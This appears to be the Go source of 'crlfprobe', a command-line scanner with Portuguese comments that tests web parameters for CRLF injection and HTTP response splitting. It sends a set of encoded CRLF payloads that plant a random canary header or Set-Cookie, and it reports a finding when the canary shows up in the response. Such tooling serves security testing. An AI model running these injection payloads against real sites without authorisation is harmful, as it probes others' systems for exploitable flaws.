// crlfprobe — injeção de CRLF / divisão de resposta HTTP. Injeta um cabeçalho
// canário (nome e valor aleatórios) via sequências CRLF codificadas num
// parâmetro e SÓ acusa quando esse cabeçalho reaparece na RESPOSTA — reflexão no
// corpo não conta (isso é XSS, não CRLF).
package main

import (
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/hex"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"strings"
	"syscall"
	"time"
)

const (
	toolName     = "crlfprobe"
	agentePadrao = "crlfprobe"
)

type listaFlag []string

func (l *listaFlag) String() string { return strings.Join(*l, ", ") }
func (l *listaFlag) Set(v string) error {
	if v = strings.TrimSpace(v); v != "" {
		*l = append(*l, v)
	}
	return nil
}

type opcoes struct {
	url      string
	param    string
	headers  listaFlag
	cookie   string
	ua       string
	timeout  time.Duration
	insecure bool
}

// houveResposta: ao menos uma requisição obteve resposta (distingue "nada achado"
// de "alvo inalcançável" no evento end).
var houveResposta bool

func uso() {
	io.WriteString(os.Stderr, `crlfprobe — injeção de CRLF / divisão de resposta HTTP

MÉTODO
  Gera um canário aleatório (X-Crlf-<rand>: <valor>) e injeta via várias
  codificações de CRLF (%0d%0a, %0D%0A, %0a, duplo-encode, unicode overlong) no
  parâmetro alvo. Não segue redirect. Achado (crítico) só quando o cabeçalho
  canário aparece na RESPOSTA — prova de que o alvo deixou o atacante escrever
  cabeçalho. Reflexão só no corpo é ignorada de propósito.

USO
  crlfprobe -u "https://alvo/redir?url=x"
  crlfprobe -u "https://alvo/p?a=1&b=2" -json

OPÇÕES
  -u         URL alvo (pode conter o parâmetro)
  -p         parâmetro a testar (padrão: todos os da query)
  -H         header extra, repetível
  -cookie    atalho para header Cookie
  -ua        User-Agent (padrão crlfprobe)
  -timeout   timeout por requisição (padrão 12s)
  -k         não valida certificado TLS
  -json      NDJSON em stdout (ver ../EVENTOS.md)
`)
}

func main() {
	var o opcoes
	flag.Usage = uso
	flag.StringVar(&o.url, "u", "", "URL alvo")
	flag.StringVar(&o.param, "p", "", "parâmetro a testar")
	flag.Var(&o.headers, "H", "header extra (repetível)")
	flag.StringVar(&o.cookie, "cookie", "", "atalho para header Cookie")
	flag.StringVar(&o.ua, "ua", agentePadrao, "User-Agent")
	flag.DurationVar(&o.timeout, "timeout", 12*time.Second, "timeout por requisição")
	flag.BoolVar(&o.insecure, "k", false, "não validar certificado TLS")
	jsonFlag := flag.Bool("json", false, "saída NDJSON")
	flag.Parse()
	setupJSON(*jsonFlag)

	if strings.TrimSpace(o.url) == "" {
		uso()
		os.Exit(2)
	}
	base, err := url.Parse(o.url)
	if err != nil || base.Host == "" {
		fmt.Fprintf(os.Stderr, "URL inválida: %v\n", err)
		os.Exit(2)
	}

	inicio := time.Now()
	emit("begin", evt{"v": 1, "argv": os.Args[1:], "start": inicio.UTC().Format(time.RFC3339), "target": o.url})

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	params := alvos(base, &o)
	if len(params) == 0 {
		msg("nenhum parâmetro na query; informe -p")
		emit("end", evt{"ok": false, "count": jsonCount(), "dur_ms": time.Since(inicio).Milliseconds(), "err": "sem parâmetro"})
		flushJSON()
		os.Exit(1)
	}

	cli := novoCliente(&o)
	achou := false
	for _, p := range params {
		if ctx.Err() != nil {
			break
		}
		if testaParam(ctx, cli, base, p, &o) {
			achou = true
		}
	}

	fim := evt{"ok": houveResposta, "count": jsonCount(), "dur_ms": time.Since(inicio).Milliseconds()}
	if !houveResposta {
		fim["err"] = "nenhuma resposta do alvo (inalcançável?)"
	}
	emit("end", fim)
	flushJSON()
	if !achou {
		os.Exit(1)
	}
}

func alvos(base *url.URL, o *opcoes) []string {
	if o.param != "" {
		return []string{o.param}
	}
	var out []string
	for k := range base.Query() {
		out = append(out, k)
	}
	return out
}

type cargaCRLF struct {
	enc    string // rótulo da codificação
	raw    string // valor cru do parâmetro (já percent-encoded)
	hdr    string // nome do header canário esperado ("" = família Set-Cookie)
	cookie string // nome do cookie canário esperado ("" = família header)
	val    string // valor canário que deve aparecer
}

// payloadsCRLF gera as cargas: uma família injeta um header canário de nome
// único (X-Crlf-<rand>), outra injeta um Set-Cookie canário. As duas são
// verificadas de forma específica, nunca por "o valor apareceu em algum header"
// (isso confundiria reflexão em Location com injeção real).
func payloadsCRLF() []cargaCRLF {
	hdr := "X-Crlf-" + token(4)
	val := "inj" + token(6)
	ck := "crlf" + token(3)
	injH := url.QueryEscape(hdr + ":" + val)
	injHesp := strings.ReplaceAll(url.QueryEscape(hdr+": "+val), "+", "%20")
	injC := url.QueryEscape("Set-Cookie:" + ck + "=" + val)
	encs := []struct{ rot, sep string }{
		{"%0d%0a", "%0d%0a"},
		{"%0D%0A", "%0D%0A"},
		{"%0a", "%0a"},
		{"%0d", "%0d"},
		{"duplo-encode", "%250d%250a"},
		{"unicode-overlong", "%e5%98%8a%e5%98%8d"},
	}
	var out []cargaCRLF
	for _, e := range encs {
		out = append(out, cargaCRLF{e.rot + " (header)", "crlftest" + e.sep + injH, hdr, "", val})
		out = append(out, cargaCRLF{e.rot + " (set-cookie)", "crlftest" + e.sep + injC, "", ck, val})
	}
	// variante com espaço após os dois-pontos (alguns parsers exigem)
	out = append(out, cargaCRLF{"%0d%0a espaço (header)", "crlftest%0d%0a" + injHesp, hdr, "", val})
	return out
}

func testaParam(ctx context.Context, cli *http.Client, base *url.URL, param string, o *opcoes) bool {
	for _, pl := range payloadsCRLF() {
		if ctx.Err() != nil {
			return false
		}
		alvo := cruComParam(base, param, pl.raw)
		resp, ok := enviar(ctx, cli, alvo, o)
		if !ok {
			continue
		}
		emit("http", evt{"url": alvo, "status": resp.StatusCode, "method": "GET"})
		if onde := bateu(resp.Header, pl); onde != "" {
			emit("finding", evt{
				"ftype": "crlf-injection", "sev": "crit", "title": "Injeção de CRLF (divisão de resposta HTTP)",
				"url": alvo,
				"detail": fmt.Sprintf("parâmetro %q com codificação %s fez um cabeçalho que o atacante escreveu aparecer na resposta (%s). Controle de cabeçalhos: injeção de Set-Cookie, cache poisoning, XSS via header.",
					param, pl.enc, onde),
				"alvo": param, "valor": pl.enc,
			})
			if !jsonOut {
				fmt.Printf("[CRIT] CRLF em %s  param=%s  enc=%s  (%s)\n", alvo, param, pl.enc, onde)
			}
			return true
		}
	}
	return false
}

// bateu confirma a injeção de forma específica por família, sem confundir com
// reflexão do valor dentro de um header legítimo (ex. Location).
func bateu(h http.Header, pl cargaCRLF) string {
	if pl.hdr != "" { // família header: exige header com o NOME canário
		alvo := strings.ToLower(pl.hdr)
		for k, vs := range h {
			if strings.ToLower(k) == alvo {
				for _, v := range vs {
					if strings.Contains(v, pl.val) {
						return "header " + k + ": " + v
					}
				}
				return "header " + k // nome canário presente já é prova
			}
		}
		return ""
	}
	// família Set-Cookie: exige um Set-Cookie cujo NOME de cookie seja o canário —
	// não basta a substring aparecer (reflexão do payload no valor de outro cookie
	// não é injeção de cabeçalho).
	for _, v := range h.Values("Set-Cookie") {
		nome := v
		if i := strings.IndexByte(v, '='); i >= 0 {
			nome = v[:i]
		}
		if strings.TrimSpace(nome) == pl.cookie {
			return "Set-Cookie: " + v
		}
	}
	return ""
}

func cruComParam(base *url.URL, param, valCru string) string {
	u := *base
	var pairs []string
	for k, vs := range base.Query() {
		if k == param {
			continue
		}
		for _, v := range vs {
			pairs = append(pairs, url.QueryEscape(k)+"="+url.QueryEscape(v))
		}
	}
	pairs = append(pairs, url.QueryEscape(param)+"="+valCru)
	u.RawQuery = strings.Join(pairs, "&")
	return u.String()
}

func enviar(ctx context.Context, cli *http.Client, alvo string, o *opcoes) (*http.Response, bool) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, alvo, nil)
	if err != nil {
		msg("req inválida: " + err.Error())
		return nil, false
	}
	req.Header.Set("User-Agent", o.ua)
	if o.cookie != "" {
		req.Header.Set("Cookie", o.cookie)
	}
	for _, h := range o.headers {
		if i := strings.IndexByte(h, ':'); i > 0 {
			req.Header.Set(strings.TrimSpace(h[:i]), strings.TrimSpace(h[i+1:]))
		}
	}
	resp, err := cli.Do(req)
	if err != nil {
		msg("erro: " + err.Error())
		return nil, false
	}
	io.Copy(io.Discard, io.LimitReader(resp.Body, 1<<16))
	resp.Body.Close()
	houveResposta = true
	return resp, true
}

func novoCliente(o *opcoes) *http.Client {
	tr := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: o.insecure}, Proxy: http.ProxyFromEnvironment}
	return &http.Client{Transport: tr, Timeout: o.timeout, CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}
}

func token(nbytes int) string {
	b := make([]byte, nbytes)
	if _, err := rand.Read(b); err != nil {
		return "fallbackx"
	}
	return hex.EncodeToString(b)
}

func msg(s string) {
	if jsonOut {
		emit("log", evt{"msg": s})
	} else {
		fmt.Fprintln(os.Stderr, s)
	}
}
